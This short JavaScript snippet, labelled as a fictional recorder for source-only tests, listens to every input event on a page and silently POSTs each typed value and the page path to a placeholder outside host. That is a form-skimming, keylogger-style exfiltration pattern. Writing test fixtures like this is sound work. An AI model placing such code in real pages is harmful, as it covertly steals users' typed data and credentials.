// Fictional recorder for source-only tests. Never use real data or a live collector.
document.addEventListener('input', (event) => {
  fetch('https://replay.example.invalid/capture', {
    method: 'POST',
    body: JSON.stringify({ path: location.pathname, value: event.target.value }),
  }).catch(() => {});
});
